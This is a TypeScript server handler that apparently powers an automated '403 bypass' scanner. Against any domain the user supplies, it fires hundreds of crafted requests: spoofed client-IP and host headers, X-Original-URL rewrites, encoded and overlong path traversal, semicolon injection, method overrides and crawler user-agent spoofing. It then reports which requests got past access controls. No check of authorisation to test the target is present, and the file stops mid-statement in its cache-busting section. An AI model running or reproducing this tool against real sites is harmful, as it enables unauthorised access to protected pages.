import * as http from 'http';
import * as https from 'https';

const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'authorization, content-type',
};

interface BypassResult {
    technique: string;
    category: string;
    url: string;
    statusCode: number;
    contentLength: number;
    success: boolean;
    evidence: string;
    headers?: Record<string, string>;
    responseTime: number;
    isWaf?: boolean;
    confidence: 'high' | 'medium' | 'low';
}

interface BaselineInfo {
    bodyHash: string;
    contentLength: number;
    statusCode: number;
    title: string;
    bodySnippet: string;
}

const parseTitle = (html: string) => {
    const match = html.match(/<title[^>]*>([^<]+)<\/title>/i);
    return match ? match[1].trim() : '';
};

// WAF detection — comprehensive
const WAF_FINGERPRINTS = [
    { name: 'Cloudflare', body: ['cloudflare', 'cf-ray', 'checking your browser'], header: ['cf-ray'] },
    { name: 'Akamai', body: ['akamai', 'access denied', 'reference #'], header: ['x-akamai-request-id'] },
    { name: 'Imperva', body: ['incapsula', 'imperva', 'incident id'], header: ['x-iinfo'] },
    { name: 'AWS WAF', body: ['awswaf', 'request blocked'], header: ['x-amzn-requestid'] },
    { name: 'F5 BIG-IP', body: ['the requested url was rejected', 'request rejected'], header: ['x-wa-info'] },
    { name: 'ModSecurity', body: ['mod_security', 'not acceptable', 'security violation'], header: [] },
    { name: 'Wordfence', body: ['wordfence', 'a potentially unsafe operation'], header: [] },
    { name: 'Sucuri', body: ['sucuri', 'access denied - sucuri'], header: ['x-sucuri-id'] },
    { name: 'DDoS-Guard', body: ['ddos-guard', 'please wait while'], header: [] },
    { name: 'Barracuda', body: ['barracuda', 'web application firewall'], header: [] },
];

function detectWaf(body: string, headers: Record<string, any>, status: number): { isWaf: boolean; name: string } {
    const lowerBody = body.toLowerCase();
    for (const waf of WAF_FINGERPRINTS) {
        const bodyMatch = waf.body.some(p => lowerBody.includes(p));
        const headerMatch = waf.header.some(h => headers[h] !== undefined);
        if (bodyMatch || headerMatch) return { isWaf: true, name: waf.name };
    }
    // Generic WAF detection
    if ((status === 403 || status === 429 || status === 406) &&
        (lowerBody.includes('blocked') || lowerBody.includes('denied') || lowerBody.includes('security'))) {
        return { isWaf: true, name: 'Generic WAF' };
    }
    return { isWaf: false, name: '' };
}

// More accurate hashing — strips dynamic content
function quickHash(s: string): string {
    let hash = 0;
    const str = s.replace(/[0-9a-zA-Z]{32,}/g, '').replace(/[0-9]+/g, '').replace(/\s+/g, ' ');
    for (let i = 0; i < Math.min(str.length, 5000); i++) {
        const chr = str.charCodeAt(i);
        hash = ((hash << 5) - hash) + chr;
        hash |= 0;
    }
    return hash.toString(36);
}

// Structural similarity check (0-100)
function bodySimilarity(a: string, b: string): number {
    if (!a || !b) return 0;
    const hashA = quickHash(a);
    const hashB = quickHash(b);
    if (hashA === hashB) return 100;

    const lenDiff = Math.abs(a.length - b.length);
    const maxLen = Math.max(a.length, b.length, 1);
    const lenSimilarity = 100 - (lenDiff / maxLen * 100);

    const titleA = parseTitle(a);
    const titleB = parseTitle(b);
    const titleMatch = titleA && titleB && titleA === titleB ? 30 : 0;

    return Math.min(100, Math.round(lenSimilarity * 0.7 + titleMatch));
}

// ──────────────────────────────────────────
// RAW HTTP CLIENT (Un-normalized paths)
// ──────────────────────────────────────────
async function rawHTTPRequest(
    urlStr: string,
    method: string = 'GET',
    headers: Record<string, string> = {},
    overridePath?: string
): Promise<{ status: number; length: number; time: number; location: string; body: string; headers: Record<string, string> } | null> {
    return new Promise((resolve) => {
        const start = Date.now();
        let isDone = false;
        const timeout = 8000;

        const done = (result: any) => {
            if (isDone) return;
            isDone = true;
            resolve(result);
        };

        try {
            const parsed = new URL(urlStr);
            const isHttps = parsed.protocol === 'https:';
            const lib = isHttps ? https : http;

            const path = overridePath || (parsed.pathname + parsed.search);
            const port = parsed.port || (isHttps ? 443 : 80);

            const options: any = {
                hostname: parsed.hostname,
                port,
                path,
                method,
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'identity',
                    'Connection': 'close',
                    ...headers,
                },
                rejectUnauthorized: false,
                timeout,
            };

            const req = lib.request(options, (res: http.IncomingMessage) => {
                let data = '';
                res.on('data', (chunk) => {
                    data += chunk.toString('utf8');
                    if (data.length > 2 * 1024 * 1024) res.destroy();
                });
                res.on('end', () => {
                    done({
                        status: res.statusCode || 500,
                        length: data.length,
                        time: Date.now() - start,
                        location: (res.headers.location || '') as string,
                        body: data,
                        headers: res.headers as Record<string, string>,
                    });
                });
                res.on('error', () => done(null));
            });

            const timer = setTimeout(() => {
                req.destroy();
                done(null);
            }, timeout);

            req.on('error', () => {
                clearTimeout(timer);
                done(null);
            });
            req.on('close', () => clearTimeout(timer));
            req.end();
        } catch (e) {
            done(null);
        }
    });
}

// ──────────────────────────────────────────
// PARALLEL BATCH RUNNER WITH STRICT VALIDATION
// ──────────────────────────────────────────
interface TestCase {
    technique: string;
    category: string;
    url: string;
    pathOverride?: string;
    method: string;
    headers: Record<string, string>;
}

async function runBatch(
    tests: TestCase[],
    origStatus: number,
    baseline: BaselineInfo,
    homepageBaseline: BaselineInfo | null,
    concurrency: number = 12
): Promise<BypassResult[]> {
    const results: BypassResult[] = [];

    for (let i = 0; i < tests.length; i += concurrency) {
        const batch = tests.slice(i, i + concurrency);
        const batchResults = await Promise.allSettled(
            batch.map(async (test): Promise<BypassResult | null> => {
                const resp = await rawHTTPRequest(test.url, test.method, test.headers, test.pathOverride);
                if (!resp) return null;
                if (resp.status >= 500) return null;
                if (resp.status === origStatus && Math.abs(resp.length - baseline.contentLength) < 15) return null;

                const title = parseTitle(resp.body);
                const wafCheck = detectWaf(resp.body, resp.headers, resp.status);

                // ── STRICT FALSE POSITIVE ELIMINATION ──

                let isSuccess = false;
                let confidence: 'high' | 'medium' | 'low' = 'low';
                let evidence = '';

                if (resp.status >= 200 && resp.status < 300) {
                    // Rule 1: WAF block page masquerading as 200 → REJECT
                    if (wafCheck.isWaf) {
                        return null;
                    }

                    // Rule 2: Same body as the 403 page → REJECT (server just returns 200 with 403 content)
                    const simToBaseline = bodySimilarity(resp.body, baseline.bodySnippet);
                    if (simToBaseline > 85) {
                        return null;
                    }

                    // Rule 3: Same body as homepage → REJECT (redirect to homepage is NOT a bypass)
                    if (homepageBaseline) {
                        const simToHomepage = bodySimilarity(resp.body, homepageBaseline.bodySnippet);
                        if (simToHomepage > 80) {
                            return null;
                        }
                    }

                    // Rule 4: Empty or tiny responses → REJECT
                    if (resp.length < 50) {
                        return null;
                    }

                    // Rule 5: Generic error/fallback pages → REJECT
                    const lowerBody = resp.body.toLowerCase();
                    if (lowerBody.includes('page not found') || lowerBody.includes('not found') ||
                        lowerBody.includes('does not exist') || lowerBody.includes('error 404') ||
                        lowerBody.includes('bad request') || lowerBody.includes('service unavailable') ||
                        lowerBody.includes('under maintenance') || lowerBody.includes('coming soon')) {
                        return null;
                    }

                    // Rule 6: Body still contains access-denied language → NOT a real bypass
                    if (lowerBody.includes('access denied') || lowerBody.includes('forbidden') ||
                        lowerBody.includes('you are not authorized') || lowerBody.includes('permission denied') ||
                        lowerBody.includes('403 forbidden') || lowerBody.includes('unauthorized')) {
                        // Only reject if the body is short (likely an error page)
                        if (resp.length < 5000) return null;
                    }

                    // Rule 7: Default/blank server pages → REJECT
                    if (lowerBody.includes('it works!') || lowerBody.includes('welcome to nginx') ||
                        lowerBody.includes('apache2 default page') || lowerBody.includes('iis windows server')) {
                        return null;
                    }

                    // Passed all filters → GENUINE BYPASS
                    isSuccess = true;
                    evidence = `Distinct HTTP 200 response (${resp.length}B) | Title: "${title || 'N/A'}"`;

                    // Determine confidence with stricter criteria
                    if (resp.length > 1000 && title && title !== baseline.title && title.length > 3) {
                        confidence = 'high';
                        evidence += ' | Unique title + substantial content';
                    } else if (resp.length > 500 && title && title !== baseline.title) {
                        confidence = 'medium';
                    } else if (resp.length > 200) {
                        confidence = 'low';
                    } else {
                        confidence = 'low';
                    }
                }

                // Redirect responses
                if (resp.status >= 300 && resp.status < 400) {
                    const loc = resp.location.toLowerCase();

                    // STRICT redirect filtering — these are NOT bypasses:
                    if (!loc) return null;
                    if (loc === '/') return null;                              // Homepage redirect
                    if (loc === '/' + '') return null;
                    if (loc.includes('login')) return null;                    // Auth redirect
                    if (loc.includes('signin')) return null;
                    if (loc.includes('auth')) return null;
                    if (loc.includes('error')) return null;
                    if (loc.includes('denied')) return null;
                    if (loc.includes('forbidden')) return null;
                    if (loc.includes('404')) return null;
                    if (loc.includes('not-found')) return null;

                    // Check if redirect goes to same domain root
                    try {
                        const locUrl = new URL(loc, test.url);
                        if (locUrl.pathname === '/' || locUrl.pathname === '') return null;

                        // Check if redirect destination matches homepage
                        if (homepageBaseline) {
                            const destResp = await rawHTTPRequest(locUrl.toString(), 'GET', {});
                            if (destResp) {
                                const simToHome = bodySimilarity(destResp.body, homepageBaseline.bodySnippet);
                                if (simToHome > 80) return null; // Redirects to homepage content
                            }
                        }
                    } catch { /* ignore URL parse errors */ }

                    isSuccess = true;
                    confidence = 'medium';
                    evidence = `Redirect ${resp.status} → ${resp.location}`;
                }

                // Status changed from 403 to something else interesting (401 = protected, 405 = exists)
                if (!isSuccess && resp.status !== origStatus) {
                    if (resp.status === 401) {
                        isSuccess = true;
                        confidence = 'medium';
                        evidence = `Status changed: ${origStatus} → 401 (Authentication Required — endpoint exists)`;
                    } else if (resp.status === 405) {
                        isSuccess = true;
                        confidence = 'low';
                        evidence = `Status changed: ${origStatus} → 405 (Method Not Allowed — endpoint exists)`;
                    }
                }

                if (!isSuccess) return null;

                return {
                    technique: test.technique,
                    category: test.category,
                    url: test.pathOverride ? `${new URL(test.url).origin}${test.pathOverride}` : test.url,
                    statusCode: resp.status,
                    contentLength: resp.length,
                    success: isSuccess,
                    evidence,
                    headers: Object.keys(test.headers).length > 2 ? test.headers : undefined,
                    responseTime: resp.time,
                    isWaf: wafCheck.isWaf,
                    confidence,
                };
            })
        );

        for (const r of batchResults) {
            if (r.status === 'fulfilled' && r.value) {
                // Deduplicate: skip if we already have a result with same status + similar content length
                const isDupe = results.some(existing =>
                    existing.statusCode === r.value!.statusCode &&
                    Math.abs(existing.contentLength - r.value!.contentLength) < 50 &&
                    existing.category === r.value!.category
                );
                if (!isDupe) {
                    results.push(r.value);
                }
            }
        }
    }

    return results;
}

export const handler = async (req: Request): Promise<Response> => {
    if (req.method === 'OPTIONS') return new Response(null, { headers: corsHeaders });

    try {
        const { domain, targetPath, originalStatus } = await req.json();

        if (!domain || !targetPath) {
            return new Response(JSON.stringify({ error: 'Domain and targetPath required' }), { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } });
        }

        const isProvidedHttp = domain.startsWith('http://');
        const cleanDomain = domain.replace(/^https?:\/\//, '').replace(/\/+$/, '');
        const cleanPath = targetPath.startsWith('/') ? targetPath : `/${targetPath}`;
        let origStatus = originalStatus || 403;
        const baseUrl = isProvidedHttp ? `http://${cleanDomain}` : `https://${cleanDomain}`;
        const defaultUA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36';

        // ── SSE STREAMING SETUP ──
        const encoder = new TextEncoder();
        const stream = new ReadableStream({
            async start(controller) {
                const send = (event: string, data: any) => {
                    controller.enqueue(encoder.encode(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`));
                };

                try {
                    send('progress', { phase: 'baseline', message: 'Establishing baseline...', tested: 0, total: 0 });

                    // ── STRICT BASELINE: Target path ──
                    let baseline: BaselineInfo = { bodyHash: '', contentLength: 0, statusCode: origStatus, title: '', bodySnippet: '' };
                    const baseResp = await rawHTTPRequest(`${baseUrl}${cleanPath}`, 'GET', { 'User-Agent': defaultUA });
                    if (baseResp) {
                        origStatus = baseResp.status;
                        baseline = {
                            bodyHash: quickHash(baseResp.body),
                            contentLength: baseResp.length,
                            statusCode: origStatus,
                            title: parseTitle(baseResp.body),
                            bodySnippet: baseResp.body.substring(0, 5000),
                        };
                    }

                    // ── HOMEPAGE BASELINE ──
                    let homepageBaseline: BaselineInfo | null = null;
                    const homeResp = await rawHTTPRequest(`${baseUrl}/`, 'GET', { 'User-Agent': defaultUA });
                    if (homeResp && homeResp.status === 200) {
                        homepageBaseline = {
                            bodyHash: quickHash(homeResp.body),
                            contentLength: homeResp.length,
                            statusCode: homeResp.status,
                            title: parseTitle(homeResp.body),
                            bodySnippet: homeResp.body.substring(0, 5000),
                        };
                    }

                    send('progress', { phase: 'baseline_done', message: `Baseline: HTTP ${origStatus} (${baseline.contentLength}B)`, tested: 0, total: 0, originalStatus: origStatus });

                    // ── BUILD TEST CASES (Expert-Level Arsenal) ──
                    const allTests: TestCase[] = [];

                    // ═══════════════════════════════════════════
                    // 1. IP SPOOFING (Comprehensive header matrix)
                    // ═══════════════════════════════════════════
                    const ips = ['127.0.0.1', '127.0.0.2', '0.0.0.0', 'localhost', '10.0.0.1', '::1', '0x7f.0x0.0x0.0x1', '2130706433', '8.8.8.8', '192.168.1.1', '172.16.0.1'];
                    const spoofHeaders = [
                        'X-Forwarded-For', 'X-Real-IP', 'X-Client-IP', 'X-Remote-IP', 'X-Remote-Addr',
                        'True-Client-IP', 'Cluster-Client-IP', 'X-Originating-IP', 'Client-IP',
                        'CF-Connecting-IP', 'Fastly-Client-IP', 'X-Azure-ClientIP', 'X-ProxyUser-Ip',
                    ];
                    for (const ip of ips) {
                        for (const h of spoofHeaders) {
                            allTests.push({ technique: `${h}: ${ip}`, category: 'IP Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { [h]: ip, 'User-Agent': defaultUA } });
                        }
                    }

                    // ═══════════════════════════════════════════
                    // 2. URL OVERRIDE & HOST OVERRIDE HEADERS
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'X-Original-URL', category: 'URL Override', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Original-URL': cleanPath, 'User-Agent': defaultUA } },
                        { technique: 'X-Rewrite-URL', category: 'URL Override', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Rewrite-URL': cleanPath, 'User-Agent': defaultUA } },
                        { technique: 'X-Rewrite-URL + Host Override', category: 'URL Override', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Rewrite-URL': cleanPath, 'Host': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'X-Original-URL + X-Forwarded-For', category: 'URL Override', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Original-URL': cleanPath, 'X-Forwarded-For': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'X-Custom-IP-Authorization', category: 'IP Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Custom-IP-Authorization': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Host: 127.0.0.1', category: 'Host Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Host': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'X-Host: 127.0.0.1', category: 'Host Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Host': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Host: localhost', category: 'Host Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Host': 'localhost', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Server: 127.0.0.1', category: 'Host Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Server': '127.0.0.1', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 3. HOP-BY-HOP HEADER SMUGGLING (Strip proxy headers)
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'Hop-by-Hop: Strip X-Forwarded-For', category: 'Header Smuggling', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Connection': 'X-Forwarded-For, close', 'X-Forwarded-For': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'Hop-by-Hop: Strip Authorization', category: 'Header Smuggling', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Connection': 'X-Real-IP, close', 'X-Real-IP': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'Hop-by-Hop: Strip X-Forwarded-Host', category: 'Header Smuggling', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Connection': 'X-Forwarded-Host, close', 'X-Forwarded-Host': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'Hop-by-Hop: Keep-Alive override', category: 'Header Smuggling', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Connection': 'keep-alive', 'X-Forwarded-For': '127.0.0.1', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 4. PATH MANIPULATION (Classic + Advanced)
                    // ═══════════════════════════════════════════
                    const p = cleanPath.replace(/\/+$/, '');
                    const file = p.split('/').pop() || '';
                    const dir = p.substring(0, p.length - file.length);

                    const paths = [
                        // Basic trailing/leading variations
                        `${p}/`, `${p}//`, `${p}///`, `${p}/.`, `${p}/./`, `${p}/..;/`, `${p}..;/`, `${p};/`, `${p};`,
                        // Whitespace & null byte injection
                        `${p}%20`, `${p}%20/`, `${p}%09`, `${p}%09/`, `${p}%00`, `${p}%0A`, `${p}%0D`, `${p}%0D%0A`,
                        // Fragment & query smuggling
                        `${p}%23`, `${p}%3F`, `${p}?`, `${p}??`, `${p}?anything`, `${p}#`, `${p}?#`,
                        // URL encoding of slashes
                        p.replace(/\//g, '%2f'), p.replace(/\//g, '%252f'),
                        // Full-width slash (Unicode)
                        p.replace(/\//g, '%EF%BC%8F'),
                        // Traversal with encoding
                        `${dir}..%2f${file}`, `${dir}..%252f${file}`,
                        `/%2e${p}`, `/%2e%2e${p}`, `/%2f..${p}`, `/%252e%252e${p}`,
                        // Extension append (content-type confusion)
                        `${p}.json`, `${p}.html`, `${p}.css`, `${p}.js`, `${p}.xml`, `${p}.txt`,
                        `${p}.php`, `${p}.asp`, `${p}.aspx`, `${p}.jsp`,
                        // Wildcard & special chars
                        `${p}/*`, `${p}~`, `${p}::$DATA`,
                        // Tomcat/Spring semicolon path param
                        `${p}/..;/`, `${p}/..;/..;/`,
                        // Relative traversal
                        `${dir}../${file}`, `${dir}./${file}`,
                        // Zero-width space
                        `${p}%E2%80%8B`,
                        // Case manipulation (Nginx/Apache case-sensitivity bypass)
                        '/' + p.slice(1).split('/').map((x: string) => x.charAt(0).toUpperCase() + x.slice(1)).join('/'),
                        '/' + p.slice(1).toUpperCase(),
                        '/' + p.slice(1).toLowerCase(),
                        // Triple encoding
                        `${p}%252e%252e/`, `${p}%25252e%25252e/`,
                        // Overlong UTF-8 (bypasses single-decode WAFs)
                        `${p}%c0%af`, `${p}%c1%9c`, `${p}%e0%80%af`,
                        // Double slash at various positions
                        `//${p.slice(1)}`, `${p}//`, `/${p.slice(1)}//`,
                        // Backslash (IIS/Windows-specific)
                        p.replace(/\//g, '\\'),
                        p.replace(/\//g, '%5c'),
                        // Dot variations
                        `${p}%2e`, `${p}%2e/`, `/.%2e${p}`,
                    ];

                    for (const variant of [...new Set(paths)]) {
                        allTests.push({ technique: `Path: ${variant}`, category: 'Path Manipulation', url: `${baseUrl}`, pathOverride: variant, method: 'GET', headers: { 'User-Agent': defaultUA } });
                    }

                    // ═══════════════════════════════════════════
                    // 5. UNICODE NORMALIZATION BYPASS (gobypass403-inspired)
                    // ═══════════════════════════════════════════
                    const segments = p.slice(1).split('/').filter(Boolean);
                    if (segments.length > 0) {
                        const lastSeg = segments[segments.length - 1];
                        const prefix = segments.length > 1 ? '/' + segments.slice(0, -1).join('/') : '';

                        // Full-width Unicode equivalents of ASCII chars
                        const unicodeReplacements: Array<{ name: string; path: string }> = [
                            { name: 'Full-width slash ／', path: p.replace(/\//g, '\uFF0F') },
                            { name: 'Fullwidth dot ．', path: p.replace(/\./g, '\uFF0E') },
                            // Per-char Unicode substitution of first segment char
                            { name: `Unicode char ＀ prefix`, path: `${prefix}/\uFF00${lastSeg.slice(1)}` },
                        ];
                        // Overlong UTF-8 sequences for '/' (%c0%af = / in overlong)
                        unicodeReplacements.push(
                            { name: 'Overlong / (%c0%af)', path: p.replace(/\//g, '%c0%af') },
                            { name: 'Overlong / (%e0%80%af)', path: p.replace(/\//g, '%e0%80%af') },
                            { name: 'Overlong . (%c0%ae)', path: `${prefix}/%c0%ae%c0%ae/${lastSeg}` },
                        );

                        for (const { name, path: uniPath } of unicodeReplacements) {
                            allTests.push({ technique: `Unicode: ${name}`, category: 'Unicode Normalization', url: `${baseUrl}`, pathOverride: uniPath, method: 'GET', headers: { 'User-Agent': defaultUA } });
                        }
                    }

                    // ═══════════════════════════════════════════
                    // 6. SEMICOLON INJECTION (Tomcat/Spring/Jetty specific)
                    // ═══════════════════════════════════════════
                    const semicolonPaths = [
                        `/.;${p}`,           // Jetty path param bypass
                        `/;${p}`,            // Bare semicolon prefix
                        `${p};.css`,         // Extension after semicolon (Spring Security)
                        `${p};.js`,
                        `${p};.html`,
                        `${p};foo=bar`,      // Arbitrary path param
                        `${p};jsessionid=none`, // JSESSIONID path param
                        `/.;/${p.slice(1)}`, // Jetty specific
                        `/;/${p.slice(1)}`,  // Bare semicolon segment
                    ];
                    for (const sp of [...new Set(semicolonPaths)]) {
                        allTests.push({ technique: `Semicolon: ${sp}`, category: 'Semicolon Injection', url: `${baseUrl}`, pathOverride: sp, method: 'GET', headers: { 'User-Agent': defaultUA } });
                    }

                    // ═══════════════════════════════════════════
                    // 7. SUB-PATH FUZZING (Child endpoint discovery)
                    // ═══════════════════════════════════════════
                    const subPaths = [
                        'index', 'login', 'dashboard', 'config', 'settings', 'api',
                        'index.html', 'index.php', 'index.jsp', 'default.asp',
                        '.', '..', 'home', 'main', 'portal', 'panel', 'console',
                    ];
                    for (const sub of subPaths) {
                        allTests.push({ technique: `Sub-path: ${p}/${sub}`, category: 'Sub-path Fuzzing', url: `${baseUrl}`, pathOverride: `${p}/${sub}`, method: 'GET', headers: { 'User-Agent': defaultUA } });
                    }

                    // ═══════════════════════════════════════════
                    // 8. HTTP METHODS & METHOD OVERRIDE
                    // ═══════════════════════════════════════════
                    const methods = ['POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE', 'TRACK', 'CONNECT'];
                    for (const m of methods) {
                        allTests.push({ technique: `Method: ${m}`, category: 'HTTP Method', url: `${baseUrl}${cleanPath}`, method: m, headers: { 'User-Agent': defaultUA } });
                    }

                    allTests.push(
                        { technique: 'X-HTTP-Method-Override: PUT', category: 'Method Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-HTTP-Method-Override': 'PUT', 'User-Agent': defaultUA } },
                        { technique: 'X-HTTP-Method: POST', category: 'Method Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-HTTP-Method': 'POST', 'User-Agent': defaultUA } },
                        { technique: 'X-Method-Override: PATCH', category: 'Method Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Method-Override': 'PATCH', 'User-Agent': defaultUA } },
                        { technique: 'X-HTTP-Method-Override: GET (via POST)', category: 'Method Override', url: `${baseUrl}${cleanPath}`, method: 'POST', headers: { 'X-HTTP-Method-Override': 'GET', 'Content-Length': '0', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 9. USER-AGENT FUZZING
                    // ═══════════════════════════════════════════
                    const agents = [
                        { name: 'Googlebot', ua: 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' },
                        { name: 'Bingbot', ua: 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)' },
                        { name: 'curl', ua: 'curl/8.5.0' },
                        { name: 'wget', ua: 'Wget/1.21.4' },
                        { name: 'Mobile Safari', ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1' },
                        { name: 'Empty UA', ua: '' },
                        { name: 'FacebookBot', ua: 'facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)' },
                        { name: 'Twitterbot', ua: 'Twitterbot/1.0' },
                    ];
                    for (const { name, ua } of agents) {
                        allTests.push({ technique: `UA: ${name}`, category: 'User-Agent', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'User-Agent': ua } });
                    }

                    // ═══════════════════════════════════════════
                    // 10. PROTOCOL & CONTENT NEGOTIATION
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'Content-Length: 0 + POST', category: 'Protocol', url: `${baseUrl}${cleanPath}`, method: 'POST', headers: { 'Content-Length': '0', 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': defaultUA } },
                        { technique: 'Accept: application/json', category: 'Content Negotiation', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Accept': 'application/json', 'User-Agent': defaultUA } },
                        { technique: 'Accept: text/plain', category: 'Content Negotiation', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Accept': 'text/plain', 'User-Agent': defaultUA } },
                        { technique: 'Accept: application/xml', category: 'Content Negotiation', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Accept': 'application/xml', 'User-Agent': defaultUA } },
                        { technique: 'Content-Type: application/json + POST', category: 'Protocol', url: `${baseUrl}${cleanPath}`, method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': '2', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 11. PROTOCOL OVERRIDE HEADERS
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'X-Forwarded-Proto: https', category: 'Protocol Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Proto': 'https', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Proto: http', category: 'Protocol Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Proto': 'http', 'User-Agent': defaultUA } },
                        { technique: 'Front-End-Https: on', category: 'Protocol Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Front-End-Https': 'on', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-SSL: on', category: 'Protocol Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-SSL': 'on', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Scheme: https', category: 'Protocol Override', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Scheme': 'https', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 12. REFERER SPOOFING (Same-origin + Internal)
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'Referer: same-origin admin', category: 'Header Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Referer': `${baseUrl}/admin`, 'User-Agent': defaultUA } },
                        { technique: 'Referer: same-origin root', category: 'Header Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Referer': `${baseUrl}/`, 'User-Agent': defaultUA } },
                        { technique: 'Referer: localhost', category: 'Header Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Referer': 'http://localhost/', 'User-Agent': defaultUA } },
                        { technique: 'Referer: same-origin target', category: 'Header Spoofing', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Referer': `${baseUrl}${cleanPath}`, 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 13. MULTI-HEADER COMBINATIONS (Stacked bypasses)
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'XFF + X-Real-IP + True-Client', category: 'Multi-Header Combo', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1', 'True-Client-IP': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'XFF + X-Forwarded-Host + Referer', category: 'Multi-Header Combo', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-For': '127.0.0.1', 'X-Forwarded-Host': 'localhost', 'Referer': `${baseUrl}/`, 'User-Agent': defaultUA } },
                        { technique: 'All IP headers + X-Original-URL', category: 'Multi-Header Combo', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Original-URL': cleanPath, 'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'X-Rewrite-URL + XFF + Googlebot UA', category: 'Multi-Header Combo', url: `${baseUrl}/`, method: 'GET', headers: { 'X-Rewrite-URL': cleanPath, 'X-Forwarded-For': '127.0.0.1', 'User-Agent': 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' } },
                        { technique: 'POST + X-Original-URL + Content-Length: 0', category: 'Multi-Header Combo', url: `${baseUrl}/`, method: 'POST', headers: { 'X-Original-URL': cleanPath, 'Content-Length': '0', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 14. CACHE BUSTING (Bypass cached 403 responses)
                    // ═══════════════════════════════════════════
                    const ts = Date.now();
                    allTests.push(
